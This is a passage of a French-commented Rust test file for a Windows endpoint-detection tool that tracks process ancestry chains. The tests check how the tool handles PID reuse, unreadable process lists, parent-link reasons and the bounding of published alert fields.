            arbre.fixer_pid_service(PID_SERVICE_ESSAI);
            arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
            arbre.creation_a(150, Some(4), &explorateur, None, Some(t));
            arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(naissance));
            arbre.creation_a(300, Some(200), r"C:\P\pwsh.exe", None, Some(t + 20));
            arbre.signaler(200, 5, "premier");
            arbre.signaler(300, 7, "second");
            let liste = liste_t1(&[(100, "explorer", 4), (150, "explorer", 4), (200, nom, parent), (300, "pwsh", 200)]);
            arbre.maj_avec(&liste, &|_| String::new(), &|pid| { assert_eq!(pid, 200, "lue seulement en cas de différence"); lue });
            let cas = format!("{nom} {parent} {lue:?}");
            assert_eq!(arbre.anciens(), usize::from(!vivant), "{cas}");
            // Entrée corrigée (ou remplacée) : plus aucune différence, rien n'est relu
            arbre.maj_avec(&liste, &|_| String::new(), &|_| panic!("relue : {nom} {parent}"));
            assert_eq!(arbre.anciens(), usize::from(!vivant), "{cas}");
            let chaines = arbre.chaines();
            let c = chaines.iter().find(|c| c.noeuds.iter().any(|n| n.nom == "pwsh")).expect("chaîne de pwsh");
            assert_eq!((c.score, c.noeuds.len(), c.noeuds[0].vivant, c.noeuds[0].fin_ft.is_none()), (12, 2, vivant, vivant), "{cas}");
            if vivant {
                assert_eq!((c.noeuds[0].nom.as_str(), c.noeuds[0].parent_pid, c.noeuds[0].naissance_ft), (nom, parent, naissance), "{cas}");
                // Audit, A-1 : le même 4688 lu une seconde fois (nom et parent d'origine) n'efface ni l'entrée corrigée ni ses signaux
                arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(naissance));
                assert_eq!((arbre.anciens(), arbre.signaux_test(200)), (0, 1), "{cas}, 4688 relu");
            }
        }
    }
    // Parent corrigé vers le service : l'enfant hors de ses programmes est signalé, comme à l'entrée (T1134.004)
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(200, Some(100), r"C:\U\x.exe", None, Some(naissance));
    arbre.maj_avec(&liste_t1(&[(100, "explorer", 4), (200, "x", PID_SERVICE_ESSAI)]), &|_| String::new(), &|_| Some(naissance));
    assert_eq!((arbre.anciens(), arbre.signaux_test(200)), (0, 1));
    assert_eq!(arbre.signal_test(200).1, ["T1134.004"]);
    // Entrée posée par une liste (heure approchée) : les deux noms viennent de la même source, la différence est une reprise
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)], &[(100, &explorateur)]);
    arbre.maj_avec(&liste_t1(&[(100, "explorer", 4), (200, "git", 100), (300, "pwsh", 200)]), &|_| String::new(), &|_| panic!("heure approchée : rien à lire"));
    assert_eq!(arbre.anciens(), 1);
    assert!(include_str!("chaines.rs").contains("self.maj_avec(liste, &crate::natif::chemin_processus, &crate::natif::creation_processus);"), "câblage");
}

/// D-13 : quand tous les signaux sont ceux d'un ancêtre dont le PID est repris, l'alerte ne donne pas ce PID (il désigne
/// maintenant un autre programme, une action de réponse s'y tromperait)
#[test]
fn d13_alerte_sans_pid_repris() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)], &[(100, &explorateur)]);
    arbre.signaler(200, 5, "premier");
    arbre.signaler(200, 7, "second");
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (300, "pwsh", 200)]));
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "notepad", 100), (300, "pwsh", 200)]));
    let a = arbre.alertes(&arbre.chaines());
    assert_eq!(a.iter().map(|a| (a.processus.as_str(), a.score, a.pid)).collect::<Vec<_>>(), [("cmd", 12, None)]);
}

/// D-13, mémoire bornée : un ancien porteur dont plus aucun processus suivi ne descend est oublié ; au-delà d'`ANCIENS_MAX`
/// le plus ancien sans signal est retiré, celui qui porte un signal reste. L'enfant d'un ancien porteur retiré est sa
/// propre tête (« parent-inconnu ») : il n'est jamais rattaché au repreneur
#[test]
fn d13_anciens_porteurs_bornes() {
    use crate::chaines::ANCIENS_MAX;
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)], &[(100, &explorateur)]);
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "git", 100), (300, "pwsh", 200)]));
    assert_eq!(arbre.anciens(), 1);
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "git", 100), (300, "autre", 100)]));
    assert_eq!(arbre.anciens(), 0, "enfant repris à son tour, sans enfant : plus personne n'en descend");
    let t = maintenant_ft() + 600_000_000;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
    for i in 0..=(ANCIENS_MAX as u32 + 10) {
        let h = t + 10 + 2 * u64::from(i);
        arbre.creation_a(200, Some(100), &format!(r"C:\X\p{i}.exe"), None, Some(h));
        arbre.creation_a(1000 + i, Some(200), &format!(r"C:\X\e{i}.exe"), None, Some(h + 1));
        if i == 0 {
            arbre.signaler(200, 5, "premier");
        }
    }
    assert_eq!(arbre.anciens(), ANCIENS_MAX);
    arbre.signaler(1000, 7, "second");
    arbre.signaler(1001, 7, "orphelin");
    arbre.signaler(200, 7, "porteur présent");
    assert_eq!(chaine_de(&arbre, "e0"), Some(("p0 → e0".into(), 12)), "ancien porteur avec un signal : gardé");
    assert_eq!(chaine_de(&arbre, "e1"), Some(("e1".into(), 7)), "ancien porteur retiré");
    let orphelin = arbre.chaines().into_iter().find(|c| c.racine == "e1").expect("chaîne de e1");
    assert_eq!(orphelin.noeuds[0].lien, "parent-inconnu");
}

/// D-13, interface (contrôle de source, l'action elle-même n'est pas exercée) : tuer et suspendre sont refusés sur un
/// processus de chaîne dont la fin est publiée, avant la question ; jamais sur la seule absence de la liste (« Vivant »
/// faux aussi pour un processus né depuis la dernière liste, qui doit rester arrêtable)
#[test]
fn d13_interface_refuse_un_processus_termine() {
    let gui = include_str!("../../src/Gui.cs");
    let debut = gui.find("void AgirSur(object tag, string action)").expect("AgirSur");
    let agir = &gui[debut..];
    let message = "Ce processus est terminé : son PID a pu être repris par un autre programme. Rien n'est envoyé.";
    let garde = agir.find(&format!("if (besoinPid && n != null && !string.IsNullOrEmpty(n.Fin)) {{ MessageBox.Show(L.T(\"{message}\"), \"deR4Tizer\"); return; }}"))
        .expect("garde sur la fin publiée, avec son message");
    assert!(include_str!("../../src/Langue.cs").contains(message), "message traduit");
    let question = agir.find("MessageBox.Show(libelles[action]").expect("question");
    let envoi = agir.find("Canal.Executer(").expect("envoi");
    assert!(garde < question && question < envoi, "garde avant la question et l'envoi");
    assert!(!agir[..envoi].contains("Termine(n)"), "« Vivant » n'est pas le critère");
}

/// D-14 : une liste vide est une liste illisible (`natif::processus_lu` en erreur ; le service s'y voit toujours) : aucune
/// fin n'est posée, signaux, heures et liens vers un parent déjà terminé sont gardés. Témoin : une liste lue où le
/// processus manque pose bien sa fin, et son retour est un autre processus
#[test]
fn d14_liste_illisible_ne_termine_personne() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)], &[(100, &explorateur)]);
    let vivants = liste_t1(&[(100, "explorer", 4), (300, "pwsh", 200)]);
    arbre.signaler(200, 5, "premier");
    arbre.signaler(300, 5, "deuxième");
    arbre.completer(300, r"C:\P\pwsh.exe", Some("pwsh -c x"));
    arbre.maj(&vivants);
    let avant = arbre.chaines();
    arbre.maj(&std::collections::HashMap::new());
    let pendant = arbre.chaines();
    assert_eq!(pendant.iter().map(|c| (c.resume.clone(), c.score)).collect::<Vec<_>>(), [("cmd → pwsh".to_string(), 10)]);
    assert_eq!((pendant[0].noeuds[1].vivant, pendant[0].noeuds[1].fin_ft), (true, None), "état de la dernière liste lue");
    arbre.maj(&vivants);
    let apres = arbre.chaines();
    let vue = |c: &[crate::chaines::Chaine]| c.iter().flat_map(|c| c.noeuds.iter())
        .map(|n| (n.pid, n.score, n.chemin.clone(), n.ligne_commande.clone(), n.naissance_ft, n.fin_ft, n.vivant)).collect::<Vec<_>>();
    assert_eq!(vue(&apres), vue(&avant));
    arbre.signaler(300, 5, "troisième");
    assert_eq!(arbre.alertes(&arbre.chaines()).len(), 1, "chaîne en cours gardée");
    // Témoin : liste lue sans pwsh, puis de retour
    arbre.maj(&liste_t1(&[(100, "explorer", 4)]));
    assert!(arbre.chaines()[0].noeuds[1].fin_ft.is_some());
    arbre.maj(&vivants);
    assert!(chaine_de(&arbre, "pwsh").is_none_or(|(_, s)| s == 0), "autre processus, sans les signaux de l'ancien");
}

/// D-15, cas 1 : le chemin de la tête (non générique) est appris après la première alerte : l'alerte suivante garde la
/// même entité d'incident, et la chaîne publiée aussi. Témoin : chemin connu avant la première alerte, entité « programme: »
#[test]
fn d15_entite_figee_chemin_de_tete_appris_ensuite() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let arbre_neuf = || arbre_avec_chemins(&[(100, "explorer", 4), (200, "outil", 100), (300, "cmd", 200), (400, "certutil", 300)], &[(100, &explorateur)]);
    let mut arbre = arbre_neuf();
    arbre.signaler(300, 5, "a");
    arbre.signaler(400, 7, "b");
    let a1 = arbre.alertes(&arbre.chaines());
    arbre.completer(200, r"C:\O\outil.exe", None);
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "pas de nouvelle alerte sans hausse de score");
    arbre.signaler(400, 3, "c");
    let chaines = arbre.chaines();
    let a2 = arbre.alertes(&chaines);
    assert_eq!((a1.len(), a2.len()), (1, 1));
    assert!(a1[0].entite.starts_with("chaine:outil#200@"), "{}", a1[0].entite);
    assert_eq!(crate::incidents::entite(&a1[0]), crate::incidents::entite(&a2[0]));
    assert_eq!(chaines[0].entite, a2[0].entite, "entité publiée : celle de l'alerte");
    let mut temoin = arbre_neuf();
    temoin.completer(200, r"C:\O\outil.exe", None);
    temoin.signaler(300, 5, "a");
    temoin.signaler(400, 7, "b");
    assert_eq!(temoin.alertes(&temoin.chaines())[0].entite, r"programme:C:\O\outil.exe");
}

/// D-15, cas 2 : tête cmd vue par la liste, alerte, puis son 4688 (heure exacte, antérieure) : pas de nouvelle alerte sans
/// hausse de score, même entité ensuite, et le plafond d'une heure ne repart pas de zéro
#[test]
fn d15_identite_figee_heure_exacte_apprise_ensuite() {
    let mut arbre = arbre_de_test();
    arbre.signaler(300, 5, "a");
    arbre.signaler(400, 7, "b");
    let chaines = arbre.chaines();
    let premiere_vue = chaines[0].noeuds[0].naissance_ft;
    let a1 = arbre.alertes(&chaines);
    assert_eq!(a1.len(), 1);
    arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(premiere_vue - 1_000_000));
    let chaines = arbre.chaines();
    assert_eq!((chaines[0].noeuds[0].naissance_ft, chaines[0].noeuds[0].creation_exacte), (premiere_vue - 1_000_000, true), "heure exacte prise");
    assert!(arbre.alertes(&chaines).is_empty(), "même chaîne, même score : pas de nouvelle alerte");
    assert_eq!(chaines[0].entite, a1[0].entite);
    let mut suivantes = Vec::new();
    for i in 0..5 {
        arbre.signaler(400, 3, &format!("hausse {i}"));
        suivantes.extend(arbre.alertes(&arbre.chaines()));
    }
    assert_eq!(1 + suivantes.len(), crate::chaines::PLAFOND_ALERTES_PAR_HEURE as usize, "un seul plafond pour la chaîne");
    assert!(suivantes.iter().all(|a| crate::incidents::entite(a) == crate::incidents::entite(&a1[0])));
}

// ------------------------------------------------------------ CHA : dossier d'analyse publié (T-20, étape 1)
// Champs ajoutés aux chaînes d'etat.json, en lecture seule, tirés de ce que l'arbre sait déjà (maquette et liste validées
// le 2026-11-28). La détection n'est pas touchée : les tests CHA-001 et T-1 ci-dessus sont inchangés ; les décisions
// d'arrêt de la remontée sont découpées en raisons sans changer la règle (équivalence exhaustive ci-dessous)

/// `lien_parent` découpe `parent_vivait` sans le changer : suivi exactement quand le parent vivait ; « suivi » si l'heure
/// du parent est ordonnée (4688), « suivi-approche » sinon ; sinon PID repris (né après l'enfant, marge comprise) ou
/// parent vu terminé avant la création de l'enfant
#[test]
fn t20_lien_parent_decoupe_parent_vivait() {
    use crate::chaines::{lien_parent, parent_vivait, Lien};
    let t = 1_000_000_000u64;
    let marge = 100_000_000u64;
    for np in [0, t - 1, t, t + 1, t + marge, t + marge + 1, u64::MAX] {
        for ordonne in [true, false] {
            for fin in [None, Some(0), Some(t - 1), Some(t), Some(t + 1), Some(u64::MAX)] {
                for ne in [0, t, u64::MAX] {
                    let l = lien_parent(np, ordonne, fin, ne);
                    let suivi = matches!(l, Lien::Suivi | Lien::SuiviApproche);
                    assert_eq!(suivi, parent_vivait(np, ordonne, fin, ne), "{np} {ordonne} {fin:?} {ne} : {l:?}");
                    if suivi {
                        assert_eq!(l == Lien::Suivi, ordonne, "{l:?}");
                    } else {
                        assert!(matches!(l, Lien::PidReutilise | Lien::ParentTermine), "{l:?}");
                    }
                }
            }
        }
    }
    assert_eq!(lien_parent(t, true, None, t), Lien::Suivi);
    assert_eq!(lien_parent(t + marge, false, None, t), Lien::SuiviApproche);
    assert_eq!(lien_parent(t + 1, true, None, t), Lien::PidReutilise);
    assert_eq!(lien_parent(t + marge + 1, false, None, t), Lien::PidReutilise);
    assert_eq!(lien_parent(t, true, Some(t + 5), t + 6), Lien::ParentTermine);
    assert_eq!(lien_parent(t + 1, true, Some(t - 1), t), Lien::PidReutilise, "né après et terminé avant : PID repris d'abord");
    let codes: Vec<&str> = [Lien::Suivi, Lien::SuiviApproche, Lien::RacineSysteme, Lien::ParentInconnu, Lien::PidReutilise,
        Lien::ParentTermine, Lien::ParentService, Lien::ProfondeurMax].iter().map(|l| l.code()).collect();
    assert_eq!(codes, ["suivi", "suivi-approche", "racine-systeme", "parent-inconnu", "pid-reutilise", "parent-termine", "parent-service",
        "profondeur-max"]);
    assert!(codes.iter().all(|c| c.len() <= 16 && c.bytes().all(|b| b.is_ascii_lowercase() || b == b'-')));
}

/// `arret_remontee` prend exactement les décisions de l'ancienne boucle d'`ascendance` (arrêt si parent absent, s'il ne
/// vivait pas, s'il est le service, une racine par chemin, déjà vu, PID 0 à 4, ou profondeur 32), sur toutes les
/// combinaisons ; la raison suit l'ordre des tests
#[test]
fn t20_arret_remontee_meme_regle() {
    use crate::chaines::{arret_remontee, Lien};
    let liens = [None, Some(Lien::Suivi), Some(Lien::SuiviApproche), Some(Lien::PidReutilise), Some(Lien::ParentTermine)];
    for lien in liens {
        for service in [false, true] {
            for racine in [false, true] {
                for vu in [false, true] {
                    for systeme in [false, true] {
                        for longueur in [0, 1, 31, 32, 33] {
                            let vivait = matches!(lien, Some(Lien::Suivi | Lien::SuiviApproche));
                            let ancienne = lien.is_none() || !vivait || service || racine || vu || systeme || longueur >= 32;
                            assert_eq!(arret_remontee(lien, service, racine, vu, systeme, longueur).is_some(), ancienne,
                                "{lien:?} {service} {racine} {vu} {systeme} {longueur}");
                        }
                    }
                }
            }
        }
    }
    assert_eq!(arret_remontee(None, true, true, true, true, 40), Some(Lien::ParentInconnu));
    assert_eq!(arret_remontee(Some(Lien::ParentTermine), true, true, true, true, 40), Some(Lien::ParentTermine));
    assert_eq!(arret_remontee(Some(Lien::PidReutilise), true, true, true, true, 40), Some(Lien::PidReutilise));
    assert_eq!(arret_remontee(Some(Lien::Suivi), true, true, true, true, 40), Some(Lien::ParentService));
    assert_eq!(arret_remontee(Some(Lien::Suivi), false, true, true, true, 40), Some(Lien::RacineSysteme));
    assert_eq!(arret_remontee(Some(Lien::SuiviApproche), false, false, true, true, 40), Some(Lien::PidReutilise), "boucle de PID");
    assert_eq!(arret_remontee(Some(Lien::Suivi), false, false, false, true, 40), Some(Lien::RacineSysteme), "PID 0 à 4");
    assert_eq!(arret_remontee(Some(Lien::Suivi), false, false, false, false, 32), Some(Lien::ProfondeurMax));
    assert_eq!(arret_remontee(Some(Lien::Suivi), false, false, false, false, 31), None);
}

/// Nom du parent publié pour la tête : seulement quand l'entrée de la table est le processus qui vivait à sa création ;
/// borné à 64 caractères
#[test]
fn t20_nom_du_parent_publie() {
    use crate::chaines::{nom_parent_publie, Lien};
    for (lien, attendu) in [(Lien::RacineSysteme, "explorer"), (Lien::ParentService, "explorer"), (Lien::ProfondeurMax, "explorer"),
        (Lien::PidReutilise, ""), (Lien::ParentTermine, ""), (Lien::ParentInconnu, ""), (Lien::Suivi, ""), (Lien::SuiviApproche, "")] {
        assert_eq!(nom_parent_publie(lien, Some("explorer")), attendu, "{lien:?}");
        assert_eq!(nom_parent_publie(lien, None), "", "{lien:?}");
    }
    assert_eq!(nom_parent_publie(Lien::RacineSysteme, Some(&"é".repeat(100))).chars().count(), 64);
}

/// Heures publiées au millième ; heure illisible : vide. Entité d'une chaîne : même règle que l'alerte (T-3)
#[test]
fn t20_heure_au_millieme_et_entite() {
    use crate::chaines::{entite_chaine, heure_au_millieme};
    assert_eq!(heure_au_millieme("2026-11-28 10:40:52", 134_000_000_001_234_567), "2026-11-28 10:40:52.123");
    assert_eq!(heure_au_millieme("2026-11-28 10:40:52", 134_000_000_000_009_999), "2026-11-28 10:40:52.000");
    assert_eq!(heure_au_millieme("", 134_000_000_001_234_567), "");
    assert_eq!(crate::chaines::heure_locale_ms(134_000_000_001_234_567).len(), 23);
    assert_eq!(entite_chaine(r" C:\O\outil.exe ", "outil#200@1"), r"programme:C:\O\outil.exe");
    assert_eq!(entite_chaine(r"C:\W\System32\cmd.exe", "cmd#200@1"), "chaine:cmd#200@1");
    assert_eq!(entite_chaine("", "PID 7#7@0"), "chaine:PID 7#7@0");
}

fn liste_t20(processus: &[(u32, &str, u32)]) -> std::collections::HashMap<u32, crate::natif::InfoListe> {
    processus.iter().map(|&(pid, nom, parent)| (pid, crate::natif::InfoListe { nom: nom.into(), parent })).collect()
}

/// Champs publiés par processus et par chaîne sur une chaîne aux heures exactes : explorer (racine) → WINWORD → cmd →
/// pwsh ; pwsh terminé (borne haute de fin), les autres vivants ; signaux avec code, score, heure et techniques ; identité
/// et entité égales à celles de l'alerte CHA-001. Chaîne vue par la liste seulement : liens « suivi-approche »
#[test]
fn t20_champs_publies_par_noeud() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let t = 134_000_000_000_000_000u64;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
    arbre.creation_a(200, Some(100), r"C:\O\WINWORD.exe", Some("winword /q"), Some(t + 10));
    arbre.creation_a(300, Some(200), r"C:\W\System32\cmd.exe", None, Some(t + 20));
    arbre.creation_a(400, Some(300), r"C:\P\pwsh.exe", None, Some(t + 30));
    let vivants = liste_t20(&[(100, "explorer", 4), (200, "WINWORD", 100), (300, "cmd", 200)]);
    arbre.maj_avec(&vivants, &|_| String::new(), &|_| None);
    arbre.maj_avec(&vivants, &|_| String::new(), &|_| None);
    arbre.signaler_code(300, 5, "document qui lance un interpréteur", &["T1204.002".to_string()], "PRC-001#document");
    arbre.signaler_code(400, 7, "PowerShell obscurci", &["T1059.001".to_string(), "T1027".to_string()], "PRC-002#PRC-002:obscurci");
    let chaines = arbre.chaines();
    assert_eq!(chaines.len(), 1);
    let c = &chaines[0];
    assert_eq!(c.noeuds.iter().map(|n| n.pid).collect::<Vec<_>>(), [200, 300, 400]);
    let (tete, cmd, pwsh) = (&c.noeuds[0], &c.noeuds[1], &c.noeuds[2]);
    assert_eq!((tete.lien.as_str(), tete.parent_pid, tete.parent_nom.as_str()), ("racine-systeme", 100, "explorer"));
    assert_eq!((cmd.lien.as_str(), cmd.parent_pid, cmd.parent_nom.as_str()), ("suivi", 200, ""), "parent nommé pour la tête seulement");
    assert_eq!((pwsh.lien.as_str(), pwsh.parent_pid), ("suivi", 300));
    assert!(tete.creation_exacte && cmd.creation_exacte && pwsh.creation_exacte);
    assert_eq!((tete.vivant, cmd.vivant, pwsh.vivant), (true, true, false));
    assert_eq!((tete.fin_ft, cmd.fin_ft.is_some(), pwsh.fin_ft.is_some()), (None, false, true));
    assert_eq!((tete.naissance_ft, pwsh.naissance_ft), (t + 10, t + 30));
    assert!(tete.creation.is_empty() && pwsh.fin.is_empty(), "heures mises en forme pour la copie publiée seulement");
    assert!(tete.signaux.is_empty() && tete.signaux_tronques == 0);
    let s = &pwsh.signaux[0];
    assert_eq!((s.code.as_str(), s.score, s.raison.as_str()), ("PRC-002#PRC-002:obscurci", 7, "PowerShell obscurci"));
    assert_eq!(s.techniques, ["T1059.001", "T1027"]);
    assert_eq!(s.heure.len(), 19, "heure du rattachement : {}", s.heure);
    assert_eq!(cmd.signaux[0].code, "PRC-001#document");
    assert_eq!(c.identite, format!("WINWORD#200@{:x}", t + 10));
    assert_eq!(c.entite, r"programme:C:\O\WINWORD.exe");
    let a = arbre.alertes(&chaines);
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].entite, c.entite, "même entité que l'alerte CHA-001");
    // Copie publiée : heures mises en forme ; fin vide pour un processus vivant
    let p = crate::chaines::chaine_publiee(c, &|ft| format!("h{ft}"));
    let attendue = format!("h{}", t + 10);
    assert_eq!((p.noeuds[0].creation.as_str(), p.noeuds[0].fin.as_str()), (attendue.as_str(), ""));
    assert!(p.noeuds[2].fin.starts_with('h') && p.noeuds_tronques == 0);
    assert_eq!((p.identite.as_str(), p.entite.as_str(), p.score), (c.identite.as_str(), c.entite.as_str(), c.score));
    // Vue par la liste seulement (heures approchées) : parent suivi avec la marge
    let mut liste = arbre_de_test();
    liste.signaler(300, 5, "a");
    liste.signaler(400, 7, "b");
    let c = &liste.chaines()[0];
    assert_eq!(c.noeuds.iter().map(|n| (n.pid, n.lien.as_str(), n.creation_exacte, n.vivant)).collect::<Vec<_>>(),
        [(200, "racine-systeme", false, true), (300, "suivi-approche", false, true), (400, "suivi-approche", false, true)]);
}

/// Lien de la tête quand son parent n'est pas suivi : PID repris (parent né après), parent terminé avant, parent absent
/// de la table, service de deR4Tizer (parent usurpé), profondeur maximale ; nom du parent seulement quand il est sûr
#[test]
fn t20_lien_de_la_tete() {
    let tete = |c: &crate::chaines::Chaine| (c.noeuds[0].pid, c.noeuds[0].lien.clone(), c.noeuds[0].parent_pid, c.noeuds[0].parent_nom.clone());
    // PID repris : grep (1111) né après pwsh (2222)
    let t = 134_000_000_000_000_000u64;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), r"C:\O\outil.exe", None, Some(t));
    arbre.creation_a(1111, Some(100), r"C:\G\grep.exe", None, Some(t + 50_000_000));
    arbre.creation_a(2222, Some(1111), r"C:\P\pwsh.exe", None, Some(t + 10_000_000));
    arbre.signaler(2222, 5, "a");
    let c = arbre.chaines();
    assert_eq!(tete(&c[0]), (2222, "pid-reutilise".to_string(), 1111, String::new()));
    // Parent terminé avant la création de l'enfant ; sa propre chaîne remonte à un parent absent de la table (PID 4)
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (500, "MpCmdRun", 100)], &[]);
    arbre.maj(&liste_t20(&[(100, "outil", 4)]));
    arbre.maj(&liste_t20(&[(100, "outil", 4), (600, "pwsh", 500)]));
    arbre.signaler(500, 7, "a");
    arbre.signaler(600, 5, "b");
    let mut tetes: Vec<_> = arbre.chaines().iter().map(tete).collect();
    tetes.sort();
    assert_eq!(tetes, [(100, "parent-inconnu".to_string(), 4, String::new()), (600, "parent-termine".to_string(), 500, String::new())]);
    // Parent usurpé : le service de deR4Tizer, nommé
    let service = PID_SERVICE_ESSAI;
    let mut arbre = arbre_avec_chemins(&[(service, "deR4TizerSvc", 50)], &[]);
    arbre.creation(800, Some(service), r"C:\Users\Public\outil.exe", None);
    arbre.creation(801, Some(800), r"C:\W\System32\whoami.exe", None);
    arbre.signaler(801, 7, "reconnaissance");
    assert_eq!(tete(&arbre.chaines()[0]), (800, "parent-service".to_string(), service, "deR4TizerSvc".to_string()));
    // Profondeur : 40 générations aux heures exactes, signal sur la dernière ; la tête est à 32 processus d'elle
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    for i in 0..40u32 {
        arbre.creation_a(1000 + i, Some(999 + i), &format!(r"C:\X\p{i}.exe"), None, Some(t + u64::from(i)));
    }
    arbre.signaler(1039, 5, "a");
    let c = arbre.chaines();
    assert_eq!(c[0].noeuds.len(), 32);
    assert_eq!(tete(&c[0]), (1008, "profondeur-max".to_string(), 1007, "p7".to_string()));
}

/// Prérelecture de #323, D2 : câblage d'`arret_remontee` dans la remontée, au niveau d'`Arbre::chaines` (la règle de
/// détection) : boucle de PID A ↔ B aux heures approchées (la chaîne s'arrête, tête « pid-reutilise ») ; parent PID 4
/// présent dans la liste (tête « racine-systeme », nommée) ; PID parent 0 (« parent-inconnu », jamais une racine) ;
/// deux remontées vers la même tête avec deux raisons (profondeur et boucle) : la plus petite, « pid-reutilise »
#[test]
fn t20_cablage_de_la_remontee() {
    let tete = |c: &crate::chaines::Chaine| (c.noeuds[0].pid, c.noeuds[0].lien.clone(), c.noeuds[0].parent_pid, c.noeuds[0].parent_nom.clone());
    // Boucle : 500 a pour parent 600, 600 a pour parent 500 ; signal sur 700, enfant de 500
    let mut arbre = arbre_avec_chemins(&[(500, "a", 600), (600, "b", 500), (700, "c", 500)], &[]);
    arbre.signaler(700, 5, "x");
    let c = arbre.chaines();
    assert_eq!(c.len(), 1);
    assert_eq!(c[0].noeuds.iter().map(|n| n.pid).collect::<Vec<_>>(), [600, 500, 700], "boucle coupée au PID déjà vu");
    assert_eq!(tete(&c[0]), (600, "pid-reutilise".to_string(), 500, String::new()));
    // Parent PID 4 (System) présent dans la liste : racine
    let mut arbre = arbre_avec_chemins(&[(4, "System", 0), (300, "cmd", 4)], &[]);
    arbre.signaler(300, 5, "x");
    let c = arbre.chaines();
    assert_eq!(c.iter().map(|c| c.noeuds.len()).collect::<Vec<_>>(), [1], "PID 4 n'entre pas dans la chaîne");
    assert_eq!(tete(&c[0]), (300, "racine-systeme".to_string(), 4, "System".to_string()));
    // PID parent 0 (4688 sans parent ; « [System Process] » dans la liste) : arrêt, publié « parent-inconnu »
    let mut arbre = arbre_avec_chemins(&[(0, "[System Process]", 0)], &[]);
    arbre.creation(300, None, r"C:\P\outil.exe", None);
    arbre.signaler(300, 5, "x");
    let c = arbre.chaines();
    assert_eq!(c.iter().map(|c| c.noeuds.len()).collect::<Vec<_>>(), [1]);
    assert_eq!(tete(&c[0]), (300, "parent-inconnu".to_string(), 0, String::new()));
    assert_eq!(crate::chaines::raison_publiee(0, crate::chaines::Lien::RacineSysteme), crate::chaines::Lien::ParentInconnu);
    assert_eq!(crate::chaines::raison_publiee(4, crate::chaines::Lien::RacineSysteme), crate::chaines::Lien::RacineSysteme);
    // Même tête, deux raisons : H (1000) et G (1001) parents l'un de l'autre ; 31 générations sous H (1100 à 1130).
    // Depuis 1130 : 32 processus à H, arrêt par la profondeur ; depuis G : H puis G déjà vu, arrêt par la boucle
    let mut liste: Vec<(u32, &str, u32)> = vec![(1000, "h", 1001), (1001, "g", 1000), (1100, "k", 1000)];
    for i in 1..31u32 {
        liste.push((1100 + i, "k", 1099 + i));
    }
    let mut arbre = arbre_avec_chemins(&liste, &[]);
    arbre.signaler(1130, 5, "x");
    arbre.signaler(1001, 5, "y");
    let c = arbre.chaines();
    assert_eq!(c.len(), 1, "une seule tête");
    assert_eq!(tete(&c[0]), (1000, "pid-reutilise".to_string(), 1001, String::new()), "la plus petite raison, quel que soit l'ordre");
}

/// Prérelecture de #323, D1 : l'entité publiée est celle de l'alerte CHA-001 APRÈS `borner_alerte` (160 caractères,
/// début « … » fin), même pour un chemin de tête de plus de 160 caractères
#[test]
fn t20_entite_egale_a_l_alerte_bornee() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "outil", 100), (300, "pwsh", 200), (400, "certutil", 300)],
        &[(100, &explorateur)]);
    let chemin = format!(r"C:\{}\outil.exe", "d".repeat(190));
    arbre.completer(200, &chemin, None);
    arbre.signaler(300, 5, "a");
    arbre.signaler(400, 7, "b");
    let c = arbre.chaines();
    let mut a = arbre.alertes(&c);
    assert_eq!(a.len(), 1);
    crate::commun::borner_alerte(&mut a[0]);
    assert_eq!(c[0].entite, a[0].entite);
    assert!(c[0].entite.contains(" … ") && c[0].entite.chars().count() <= crate::commun::MAX_ENTITE_ALERTE + 3, "{}", c[0].entite);
}

/// Signaux publiés bornés : 20 par processus puis compteur, code 100 caractères, 8 techniques de 9 caractères, raison 90.
/// Le score et les raisons jointes (détection, vue texte) restent ceux de tous les signaux
#[test]
fn t20_signaux_bornes() {
    let mut arbre = arbre_de_test();
    let techniques: Vec<String> = (0..12).map(|i| format!("T{:04}.{:03}xyz", 1000 + i, i)).collect();
    for i in 0..25 {
        arbre.signaler_code(300, 1, &format!("{i} {}", "r".repeat(200)), &techniques, &format!("PRC-002#{}", "c".repeat(300)));
    }
    arbre.signaler(400, 1, "b");
    let c = &arbre.chaines()[0];
    let n = c.noeuds.iter().find(|n| n.pid == 300).expect("nœud 300");
    assert_eq!((n.signaux.len(), n.signaux_tronques), (20, 5));
    assert!(n.signaux.iter().all(|s| s.code.chars().count() == 100 && s.raison.chars().count() == 90 && s.techniques.len() == 8
        && s.techniques.iter().all(|t| t.chars().count() == 9)));
